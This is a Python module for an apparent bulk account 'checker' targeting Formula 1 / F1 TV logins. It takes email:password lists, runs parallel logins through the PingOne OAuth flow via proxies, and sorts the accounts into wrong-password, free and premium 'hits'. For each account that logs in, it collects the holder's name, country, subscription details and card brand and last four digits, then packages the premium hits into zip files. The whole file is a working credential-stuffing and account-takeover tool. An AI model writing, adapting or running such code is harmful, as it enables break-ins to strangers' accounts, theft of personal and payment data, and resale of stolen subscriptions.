"""Formula 1 (F1 TV) checker (requests-only, no browser).

PingOne DaVinci OAuth2/PKCE pi.flow JSON flow (proven live
2026-12-15; the HTML/policy-start shape from Mohamad's config
dies at an ANotEqualsB resolveToValue node — extra authorize
params redirect_uri/journey/ch/scope break it):
  GET  id.formula1.com/as/authorize?response_mode=pi.flow
       &scope=openid (X-Requested-With: ping-sdk)
       -> interactionId + _links.next + form fields
          username/password
  POST _links.next {parameters:{eventType:submit,data:
       {actionKey:SIGNIN,formData:{username,password}}}}
       -> COMPLETED + authorizeResponse.code, or
          customErrorMessage password/email = wrong password
  POST id.formula1.com/as/token (authorization_code + PKCE)
       -> access_token JWT; claims carry subscriptionToken JWT
       (SubscriptionStatus, SubscribedProduct, FirstName,
       LastName, SubscriberId, SessionId, ents[{ent,country,
       syn/provider}]) + email/preferred_username.
  GET  api.formula1.com/v1/proposition-page-metadata/
       subscription-options (CD-SessionId + public apikey)
       -> subscribedProduct / renewal / cycleDate /
          renewAmount+currency / appSource /
          eligibilityAction / subscriptionId ...
  GET  id.formula1.com/as/userinfo (Bearer access_token,
       probed 200 2026-12-15) -> marketing consent /
       csgSubscriberId / region; id_token claims (name /
       email_verified) merged when present.
Premium = active paid F1 TV subscription (status active +
product present). On-hold/expired separate via classify.py.
FAST: thread-local pooled Chrome-TLS sessions, 5 requests per
account, capture from JWT claims (no extra calls for free/bad),
subscription-options only when a session id exists.
Credentials direct/CHECKER_PROXY only, never free pool.
Passwords/tokens never printed or written to results.
"""
from __future__ import annotations

import base64
import hashlib
import json
import re
import secrets
import threading

import streamcheck as sc

SERVICE = "Formula 1"
EMOJI = "🏎️"
CMD = "f1"
TV_CMD = "f1"
BULK_CAP = 500
BULK_CONCURRENCY = 12
STOP_VERDICTS = sc.STOP_VERDICTS
MAX_ACCOUNTS_PER_CODE = sc.MAX_ACCOUNTS_PER_CODE
BASE = "https://account.formula1.com"
IDP = "https://id.formula1.com"
_CLIENT_ID = "df7c78a7-b07c-4ec9-9e0e-9da2149e939f"
_POLICY_ID = "df7178db6ded1b80e7c4a604cb5a122b"
_REDIRECT = "https://account.formula1.com/#/login/"
# Public web apikey shipped in static.formula1.com bundle.
_APIKEY = "fCUCjWrKPu9ylJwRAv8BpGLEgiAuThx7"
SESSION_COOKIE_NAMES = ()

parse_f1_accounts_detailed = sc.parse_accounts_detailed
decode_qr_image = sc.decode_qr_image
_account_strength = sc.account_strength

_local = threading.local()


def parse_f1_cookies(data, filename=""):
    return []


def extract_f1_code(text):
    return None


def _session():
    s = getattr(_local, "session", None)
    if s is None:
        s = sc.make_session(BASE, BASE + "/")
        # PingOne authorize 401s with an Origin header /
        # Accept: text/html alone; browser navigation
        # headers proven live 2026-12-15.
        s.headers.pop("Origin", None)
        _local.session = s
    else:
        try:
            s.cookies.clear()
        except Exception:
            pass
    return s


def _fail(verdict, detail, email=None):
    return {"alive": False, "verdict": verdict, "detail": detail,
            "email": email,
            "capture": {"email_masked": sc.mask_email(email),
                        "checked_at": sc.checked_at()},
            "token": None}


def _jwt_claims(token):
    try:
        part = str(token or "").split(".")[1]
        part += "=" * (-len(part) % 4)
        return json.loads(base64.urlsafe_b64decode(part))
    except Exception:
        return {}


_SENSITIVE = {"token", "accesstoken", "refreshtoken", "password",
              "subscriptiontoken", "sessionid", "email", "sub",
              "nonce", "jti", "sid", "hashedsubscriberid",
              "idtoken", "picture", "at_hash", "c_hash"}

# Raw JWT / flow noise + fields promoted to proper capture rows:
# never dump these into extra_fields (Mohamad 2026-12-15).
_EXTRA_NOISE_KEYS = {
    "client_id", "iss", "iat", "exp", "aud", "scope",
    "auth_time", "acr", "journey", "env", "org", "rid",
    "hashedsubscriberid", "subscriptionstatus",
    "subscribedproduct", "firstname", "lastname",
    "subscriberid", "csgSubscriberId".lower(),
    "externalauthorizationscontextdata", "ents",
    "rightsgroupid", "origincountry", "entitledplanssummary",
    "appsource", "eligibilityaction", "renewamount",
    "currencyproperties", "subscriptionid",
    "subscriptionitemid", "cycleDate".lower(), "renewal",
    "entitlement", "marketing", "region", "name",
    "given_name", "family_name", "preferred_username",
    "email_verified", "locale", "country", "ent",
    "displaybillingcycletoggle", "amr",
}
_UUID_RE = re.compile(
    r"^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-"
    r"[0-9a-f]{4}-[0-9a-f]{12}$", re.I)
_HASH_RE = re.compile(r"^[A-Za-z0-9+/=_-]{32,}$")


def _flatten(obj, prefix="", out=None, depth=0):
    out = {} if out is None else out
    if depth > 6:
        return out
    if isinstance(obj, dict):
        for k, v in obj.items():
            if str(k).lower() in _SENSITIVE:
                continue
            path = "%s.%s" % (prefix, k) if prefix else str(k)
            if isinstance(v, dict):
                if v:
                    _flatten(v, path, out, depth + 1)
            elif isinstance(v, list):
                if v and all(not isinstance(x, (dict, list))
                             for x in v):
                    out[path] = ", ".join(str(x)[:40]
                                          for x in v[:6])
                elif v:
                    out[path + " (count)"] = len(v)
                    for x in v[:3]:
                        _flatten(x, path, out, depth + 1)
            elif v not in (None, ""):
                out[path] = v if isinstance(
                    v, (bool, int, float)) else str(v)[:80]
    elif isinstance(obj, list):
        for x in obj[:3]:
            _flatten(x, prefix, out, depth + 1)
    return out


def _extra_fields(*bodies):
    extra = {}
    for body in bodies:
        if not isinstance(body, dict):
            continue
        for path, value in _flatten(body).items():
            leaf = path.rsplit(".", 1)[-1]
            leaf = leaf.replace(" (count)", "").lower()
            if leaf in _EXTRA_NOISE_KEYS or leaf == "syn":
                continue
            if "entitledplanssummary" in path.lower() or \
                    "currencyproperties" in path.lower():
                continue  # promoted to proper rows
            if isinstance(value, str) and (
                    _UUID_RE.match(value.strip()) or
                    (_HASH_RE.match(value.strip()) and
                     any(c.isdigit() for c in value) and
                     any(c.isupper() for c in value) and
                     any(c.islower() for c in value))):
                continue  # raw ids / hashes are noise
            if "@" in str(value):
                continue  # never leak a full email via extras
            if path not in extra:
                extra[path] = value
    return dict(list(extra.items())[:60]) or None


_COUNTRY3 = {
    "NLD": "NL", "ESP": "ES", "GBR": "GB", "DEU": "DE",
    "FRA": "FR", "ITA": "IT", "BEL": "BE", "AUT": "AT",
    "CHE": "CH", "PRT": "PT", "SWE": "SE", "NOR": "NO",
    "DNK": "DK", "FIN": "FI", "POL": "PL", "CZE": "CZ",
    "HUN": "HU", "ROU": "RO", "SVK": "SK", "USA": "US",
    "CAN": "CA", "MEX": "MX", "BRA": "BR", "ARG": "AR",
    "AUS": "AU", "NZL": "NZ", "JPN": "JP", "IND": "IN",
    "ARE": "AE", "SAU": "SA", "QAT": "QA", "BHR": "BH",
    "SGP": "SG", "MYS": "MY", "IDN": "ID", "THA": "TH",
    "ZAF": "ZA", "IRL": "IE", "LUX": "LU", "LTU": "LT",
    "LVA": "LV", "EST": "EE", "HRV": "HR", "SRB": "RS",
    "GRC": "GR", "TUR": "TR", "ISR": "IL", "EGY": "EG",
    "MAR": "MA", "CHL": "CL", "COL": "CO", "PER": "PE",
    "URY": "UY", "PRY": "PY", "CRI": "CR", "PAN": "PA",
    "DOM": "DO", "GTM": "GT", "ECU": "EC", "VEN": "VE",
}


def _country2(value):
    v = str(value or "").strip().upper()
    if len(v) == 2:
        return v
    return _COUNTRY3.get(v, v or None)


def build_capture(email, claims, sub_claims, sub_api=None,
                  live_check="", userinfo=None,
                  id_claims=None):
    claims = claims or {}
    sub = sub_claims or {}
    api = sub_api or {}
    ui = userinfo or {}
    idc = id_claims or {}
    status = str(sub.get("SubscriptionStatus") or
                 sc.deep(api, ("subscriptionStatus", "status"))
                 or "")
    product = (sub.get("SubscribedProduct") or
               sc.deep(api, ("subscribedProduct", "product",
                             "planName", "packageName")))
    ents = [e for e in (sub.get("ents") or [])
            if isinstance(e, dict)]
    ent_names = [str(e.get("ent")) for e in ents
                 if e.get("ent")]
    country = sub.get("ExternalAuthorizationsContextData")
    provider = None
    for e in ents:
        if not country and e.get("ent") != "REG" and \
                e.get("country"):
            country = e.get("country")
        if not provider and e.get("syn"):
            provider = str(e["syn"]).split("_")[0].capitalize()
        if not provider and e.get("provider"):
            provider = e.get("provider")
    country = _country2(country or claims.get("country") or
                        sc.deep(api, ("country", "countryCode")))
    expiry = sc.fmt_date(sc.deep(api, (
        "cycleDate", "expiryDate", "expirationDate",
        "nextBillingDate", "renewalDate", "validUntil",
        "endDate")) or sub.get("ExpiryDate") or
        sub.get("SubscriptionExpiry"))
    days = sc.days_left(expiry)
    low = status.lower()
    on_hold = any(w in low for w in
                  ("hold", "pause", "grace", "past_due",
                   "payment_failed", "suspended")) or None
    expired = ("expired" in low or "cancelled" in low and
               days is not None and days < 0 or
               bool(product) and days is not None and days < 0)
    has_product = bool(product) and str(product).lower() not in (
        "none", "free", "registered", "reg")
    premium = bool(has_product and not on_hold and not expired
                   and low in ("active", "trial", "trialing",
                               "subscribed", "paid", ""))
    if low in ("none", "inactive", "free", "registered"):
        premium = False
    if premium:
        plan = str(product)
        if "f1" not in plan.lower():
            plan = "F1 TV " + plan
    elif expired and has_product:
        plan = str(product) + " (expired)"
    elif claims:
        plan = "Free / no subscription"
    else:
        plan = None
    renewal = sc.deep(api, ("renewal", "autoRenew",
                            "isAutoRenew"))
    price = sc.deep(api, ("renewAmount", "renewalAmount",
                          "price", "amount",
                          "subscriptionPrice"))
    if isinstance(price, dict):
        price = price.get("amount") or price.get("value")
    currency = sc.deep(api, ("currency", "currencyCode"))
    if isinstance(currency, dict):
        currency = currency.get("code")
    if not currency:
        props = sc.deep(api, ("currencyProperties",))
        if isinstance(props, dict):
            currency = props.get("code")
    app_source = sc.deep(api, ("appSource", "source"))
    eligibility = sc.deep(api, ("eligibilityAction",
                                "eligibility"))
    subscription_id = sc.deep(api, ("subscriptionId",))
    subscription_item_id = sc.deep(
        api, ("subscriptionItemId",))
    rights_group_id = sc.deep(api, ("rightsGroupId",))
    origin_country = _country2(
        sc.deep(api, ("originCountry",)))
    api_entitlement = sc.deep(api, ("entitlement",))
    if api_entitlement and str(api_entitlement) not in \
            ent_names:
        ent_names.append(str(api_entitlement))
    # userinfo (id.formula1.com/as/userinfo, probed 200):
    # marketing consent, csgSubscriberId, region.
    marketing = sc.deep(ui, (
        "marketing", "marketingOptIn", "marketingConsent",
        "emailMarketing", "marketing_opt_in", "optIn",
        "opt_in"))
    if isinstance(marketing, dict):
        marketing = sc.deep(marketing, (
            "optIn", "opt_in", "consent", "status",
            "enabled", "value"))
    region = (ui.get("p1.region") or idc.get("p1.region") or
              sc.deep(ui, ("region", "countryRegion",
                           "regionCode")))
    csg_id = sc.deep(ui, ("csgSubscriberId", "csgId")) or \
        idc.get("csgSubscriberId")
    if marketing is None:
        marketing = idc.get("marketing")
    payment = sc.deep(api, ("paymentMethod", "paymentType",
                            "provider", "billingProvider"))
    last4 = sc.deep(api, ("last4", "cardLast4", "lastFour"))
    brand = sc.deep(api, ("cardBrand", "brand", "cardType"))
    name = " ".join(x for x in (sub.get("FirstName"),
                                sub.get("LastName")) if x) or \
        idc.get("name") or claims.get("name") or \
        ui.get("name") or " ".join(
            x for x in (idc.get("given_name") or
                        ui.get("given_name"),
                        idc.get("family_name") or
                        ui.get("family_name")) if x) or None
    username = (idc.get("preferred_username") or
                claims.get("preferred_username") or
                ui.get("preferred_username"))
    if username and "@" in str(username):
        username = sc.mask_email(str(username))
    email_verified = idc.get("email_verified")
    if email_verified is None:
        email_verified = ui.get("email_verified")
    if email_verified is None:
        email_verified = claims.get("email_verified")
    cap = {
        "membership": ("Premium" if premium else
                       "On-Hold" if on_hold else
                       "Expired" if expired else
                       "Free" if claims else None),
        "plan": plan,
        "subscription_status": (
            "On Hold" if on_hold else
            "Expired" if expired else
            status or ("Active" if premium else
                       "No subscription" if claims else None)),
        "is_premium": premium if claims else None,
        "plan_active": bool(premium) if claims else None,
        "subscribed_product": sc.scalar(product),
        "entitlements": ", ".join(ent_names) or None,
        "entitlements_count": len(ent_names) or None,
        "provider": sc.scalar(provider or payment),
        "expiry": expiry,
        "next_payment_date": expiry,
        "days_left": days,
        "auto_renew": renewal if isinstance(renewal, bool)
            else sc.scalar(renewal),
        "on_hold": on_hold,
        "trial": ("trial" in low) or None,
        "price": sc.scalar(price),
        "currency": sc.scalar(currency),
        "app_source": sc.scalar(app_source),
        "eligibility": sc.scalar(eligibility),
        "subscription_id": sc.scalar(subscription_id),
        "subscription_item_id": sc.scalar(
            subscription_item_id),
        "rights_group_id": sc.scalar(rights_group_id),
        "origin_country": origin_country,
        "marketing": marketing if isinstance(marketing, bool)
            else sc.scalar(marketing),
        "region": sc.scalar(region),
        "csg_subscriber_id": sc.scalar(csg_id),
        "locale": sc.scalar(idc.get("locale") or
                            ui.get("locale")),
        "payment_method": sc.scalar(payment),
        "payment_brand": sc.scalar(brand),
        "payment_last4": sc.scalar(last4),
        "name": sc.scalar(name),
        "username": sc.scalar(username),
        "email_masked": sc.mask_email(
            idc.get("email") or ui.get("email") or
            claims.get("email") or email),
        "email_verified": email_verified,
        "country": country or _country2(
            ui.get("country") or idc.get("country")),
        "member_since": sc.fmt_date(
            claims.get("created_at") or
            idc.get("created_at") or
            ui.get("created_at") or
            sub.get("RegistrationDate")),
        "subscriber_id": sc.scalar(
            sub.get("SubscriberId") or csg_id),
        "extra_fields": _extra_fields(
            {"claims": claims, "subscription": sub,
             "api": api, "userinfo": ui,
             "id_claims": idc}),
        "login_route": None,
        "live_check": live_check or None,
        "checked_at": sc.checked_at(),
    }
    return cap


def check_f1_account(email, password, session=None):
    """PingOne pi.flow JSON login (proven live 2026-12-15).

    GET /as/authorize?response_mode=pi.flow&scope=openid
    (X-Requested-With: ping-sdk, NO redirect_uri/journey —
    those extra params make the flow die at an ANotEqualsB
    resolveToValue node) -> interactionId + next link.
    POST next {parameters:{eventType:submit,data:{actionKey:
    SIGNIN,formData:{username,password}}}} -> COMPLETED +
    authorizeResponse.code, or customErrorMessage
    "problem with your password or email" = wrong password.
    POST /as/token (code + PKCE, no redirect_uri).
    """
    s = session or _session()
    verifier = secrets.token_urlsafe(64)
    challenge = base64.urlsafe_b64encode(
        hashlib.sha256(verifier.encode()).digest()
    ).rstrip(b"=").decode()
    state = secrets.token_urlsafe(24)
    sdk = {"X-Requested-With": "ping-sdk",
           "Accept-Language": "en-US,en;q=0.9"}
    try:
        resp = sc.request(
            s, "get", IDP + "/as/authorize", timeout=20,
            params={"client_id": _CLIENT_ID,
                    "response_type": "code",
                    "response_mode": "pi.flow",
                    "scope": "openid", "state": state,
                    "nonce": secrets.token_urlsafe(24),
                    "code_challenge": challenge,
                    "code_challenge_method": "S256",
                    "acr_values": _POLICY_ID},
            headers=sdk)
        form = sc.resp_json(resp)
        submit_url = ((form.get("_links") or {}).get("next")
                      or {}).get("href")
        iid = form.get("interactionId")
        if not (submit_url and iid and
                str(submit_url).startswith(IDP + "/")):
            classified = sc.classify_error(
                SERVICE, resp.status_code, resp.text or "")
            if classified:
                return _fail(classified[0], classified[1],
                             email)
            return _fail("bot_blocked",
                         "F1 authorize HTTP %s without flow "
                         "form — password NOT proven wrong."
                         % resp.status_code, email)
        r3 = sc.request(
            s, "post", submit_url, timeout=20,
            json={"id": form.get("id"),
                  "eventName": form.get("eventName")
                  or "continue",
                  "interactionId": iid,
                  "parameters": {
                      "eventType": "submit",
                      "data": {"actionKey": "SIGNIN",
                               "formData": {
                                   "username": email,
                                   "password": password}}}},
            headers=dict(sdk, interactionId=iid))
    except Exception as exc:
        verdict = ("network_timeout" if sc._is_timeout(exc)
                   else "network")
        return _fail(verdict,
                     "F1 login %s — password NOT proven wrong."
                     % type(exc).__name__, email)
    body3 = sc.resp_json(r3)
    # Some accounts land on a field-less continue screen
    # (HTTP 200 customHTMLTemplate, no code): advance it
    # once with an empty submit before giving up.
    for _ in range(2):
        if body3.get("status") == "COMPLETED" or \
                r3.status_code != 200:
            break
        nxt = ((body3.get("_links") or {}).get("next")
               or {}).get("href")
        if not nxt or not str(nxt).startswith(IDP + "/"):
            break
        try:
            r3 = sc.request(
                s, "post", nxt, timeout=20,
                json={"id": body3.get("id"),
                      "eventName": body3.get("eventName")
                      or "continue",
                      "interactionId":
                          body3.get("interactionId"),
                      "parameters": {
                          "eventType": "submit",
                          "data": {"formData": {}}}},
                headers=dict(
                    sdk,
                    interactionId=body3.get(
                        "interactionId")))
        except Exception:
            break
        body3 = sc.resp_json(r3)
    code = ((body3.get("authorizeResponse") or {})
            .get("code"))
    if body3.get("status") != "COMPLETED" or not code:
        blob = ((body3.get("message") or "") + " " +
                (r3.text or "")).lower()
        if "captcha" in blob:
            return _fail("captcha",
                         "F1 asked for a captcha — password "
                         "NOT proven wrong.", email)
        if any(w in blob for w in (
                "problem with your password or email",
                "invalid", "incorrect", "does not match",
                "not found", "no account", "credentials")):
            return _fail("wrong_password",
                         "F1 username/password doesn't match.",
                         email)
        classified = sc.classify_error(
            SERVICE, r3.status_code, r3.text or "")
        if classified:
            return _fail(classified[0], classified[1], email)
        return _fail("login_rejected",
                     "F1 login HTTP %s (%s) — not proven "
                     "wrong password."
                     % (r3.status_code,
                        body3.get("capabilityName") or "?"),
                     email)
    try:
        r5 = sc.request(
            s, "post", IDP + "/as/token", timeout=20,
            data={"grant_type": "authorization_code",
                  "client_id": _CLIENT_ID, "code": code,
                  "code_verifier": verifier},
            headers={"Accept": "application/json"})
    except Exception as exc:
        verdict = ("network_timeout" if sc._is_timeout(exc)
                   else "network")
        return _fail(verdict,
                     "F1 token %s — password NOT proven wrong."
                     % type(exc).__name__, email)
    token_body = sc.resp_json(r5)
    access = token_body.get("access_token")
    if not access:
        return _fail("login_rejected",
                     "F1 token HTTP %s." % r5.status_code, email)
    claims = _jwt_claims(access)
    sub_claims = _jwt_claims(claims.get("subscriptionToken"))
    id_claims = _jwt_claims(token_body.get("id_token"))
    notes = "login ok; JWT claims ok"
    if id_claims:
        notes += "; id_token ok"
    userinfo = {}
    try:
        ru = sc.request(
            s, "get", IDP + "/as/userinfo", timeout=20,
            headers={"Authorization": "Bearer " + str(access),
                     "Accept": "application/json"})
        if ru.status_code == 200:
            userinfo = sc.resp_json(ru)
            notes += "; userinfo ok"
        else:
            notes += "; userinfo HTTP %s" % ru.status_code
    except Exception as exc:
        notes += "; userinfo %s" % type(exc).__name__
    sub_api = {}
    sess_id = sub_claims.get("SessionId")
    if sess_id and _APIKEY and not _APIKEY.startswith("__"):
        try:
            r6 = sc.request(
                s, "get",
                "https://api.formula1.com/v1/"
                "proposition-page-metadata/subscription-options",
                timeout=20,
                headers={"CD-DeviceType": "4",
                         "CD-SessionId": str(sess_id),
                         "apikey": _APIKEY, "locale": "en",
                         "Origin": "https://static.formula1.com",
                         "Referer": "https://static.formula1.com/"})
            if r6.status_code == 200:
                sub_api = sc.resp_json(r6)
                notes += "; subscription-options ok"
            else:
                notes += ("; subscription-options HTTP %s"
                          % r6.status_code)
        except Exception as exc:
            notes += "; subscription-options %s" % \
                type(exc).__name__
    cap = build_capture(email, claims, sub_claims, sub_api,
                        live_check=notes, userinfo=userinfo,
                        id_claims=id_claims)
    cap["login_route"] = "PingOne pi.flow OAuth PKCE mail:pass"
    return {"alive": True, "verdict": "alive",
            "detail": "F1 login ok.", "email": email,
            "capture": cap, "token": None}


def check_f1_cookies(cookies, source_name=""):
    return _fail("session_expired",
                 "F1 cookie files not supported — "
                 "send mail:pass.")


def try_f1_tv_login(code, accounts, session_factory=None):
    return {"ok": False, "verdict": "tv_not_proven",
            "detail": "F1 TV code activation not proven.",
            "tried": 0, "account": None}


CAPTURE_ROWS = [
    ("Membership", "membership"), ("Plan", "plan"),
    ("Status", "subscription_status"),
    ("Premium", "is_premium"), ("Plan active", "plan_active"),
    ("Subscribed product", "subscribed_product"),
    ("Entitlements", "entitlements"),
    ("Entitlements count", "entitlements_count"),
    ("Provider", "provider"), ("Expiry", "expiry"),
    ("Next payment date", "next_payment_date"),
    ("Days left", "days_left"), ("Auto-renew", "auto_renew"),
    ("On Hold", "on_hold"), ("Trial", "trial"),
    ("Price", "price"), ("Currency", "currency"),
    ("App source", "app_source"),
    ("Eligibility", "eligibility"),
    ("Subscription ID", "subscription_id"),
    ("Subscription item ID", "subscription_item_id"),
    ("Rights group", "rights_group_id"),
    ("Origin country", "origin_country"),
    ("Payment", "payment_method"),
    ("Payment brand", "payment_brand"),
    ("Payment last4", "payment_last4"),
    ("Name", "name"), ("Username", "username"),
    ("Email", "email_masked"),
    ("Email verified", "email_verified"),
    ("Country", "country"), ("Region", "region"),
    ("Marketing", "marketing"), ("Locale", "locale"),
    ("Member since", "member_since"),
    ("CSG Subscriber ID", "csg_subscriber_id"),
    ("Extra fields", "extra_fields"),
    ("Subscriber ID", "subscriber_id"),
    ("Login route", "login_route"),
    ("Live check", "live_check"), ("Checked at", "checked_at"),
]
_FREE_NA = {"subscribed_product", "provider", "expiry",
            "next_payment_date", "days_left", "auto_renew",
            "on_hold", "trial", "price", "currency",
            "app_source", "subscription_id",
            "subscription_item_id", "rights_group_id",
            "payment_method", "payment_brand", "payment_last4"}
_GROUPS = [
    ("Plan", "crown", "👑",
     ("membership", "plan", "subscription_status",
      "is_premium", "plan_active", "subscribed_product",
      "entitlements", "entitlements_count", "provider",
      "expiry", "next_payment_date", "days_left",
      "auto_renew", "on_hold", "trial", "price", "currency",
      "app_source", "eligibility", "subscription_id",
      "subscription_item_id", "rights_group_id",
      "origin_country")),
    ("Payment", "card", "💳",
     ("payment_method", "payment_brand", "payment_last4")),
    ("Account", "user", "👤",
     ("name", "username", "email_masked", "email_verified",
      "country", "region", "marketing", "locale",
      "member_since", "csg_subscriber_id", "extra_fields",
      "subscriber_id")),
    ("Check", "key", "🔑",
     ("login_route", "live_check", "checked_at")),
]


def plain_capture(cap, mailpass=None):
    return sc.plain_capture(cap, CAPTURE_ROWS, _FREE_NA, mailpass)


def format_f1_card(cap, footer=None):
    return sc.format_card(SERVICE, EMOJI, cap, CAPTURE_ROWS,
                          _GROUPS, _FREE_NA, footer)


def format_f1_failure(verdict, detail):
    return sc.format_failure(SERVICE, EMOJI, verdict, detail, CMD)


def format_f1_progress(done, total, hits=0, premium=0,
                       free=0, failed=0, stage="checking",
                       skipped=0, elapsed_s=None,
                       last_hits=None, bad=None, errors=None,
                       on_hold=0, expired=0):
    return sc.format_progress(SERVICE, EMOJI, done, total, hits,
                              premium, free, failed, stage,
                              skipped, elapsed_s=elapsed_s,
                              last_hits=last_hits, bad=bad,
                              errors=errors, on_hold=on_hold,
                              expired=expired)


def format_f1_summary(results, total, meta=None, stopped=None):
    return sc.format_summary(SERVICE, EMOJI, CMD, results,
                             total, meta, stopped)


def render_results_file(results, source_name="", meta=None,
                        stopped=None, total=None):
    return sc.render_results(SERVICE, CAPTURE_ROWS, _FREE_NA,
                             results, source_name, meta,
                             stopped, total)


def build_hits_zip(results, source_name=""):
    return sc.build_zip(SERVICE, CAPTURE_ROWS, _FREE_NA,
                        results, source_name)


def build_premium_zip(results, source_name=""):
    return sc.build_premium_zip(SERVICE, CAPTURE_ROWS,
                                _FREE_NA, results, source_name)
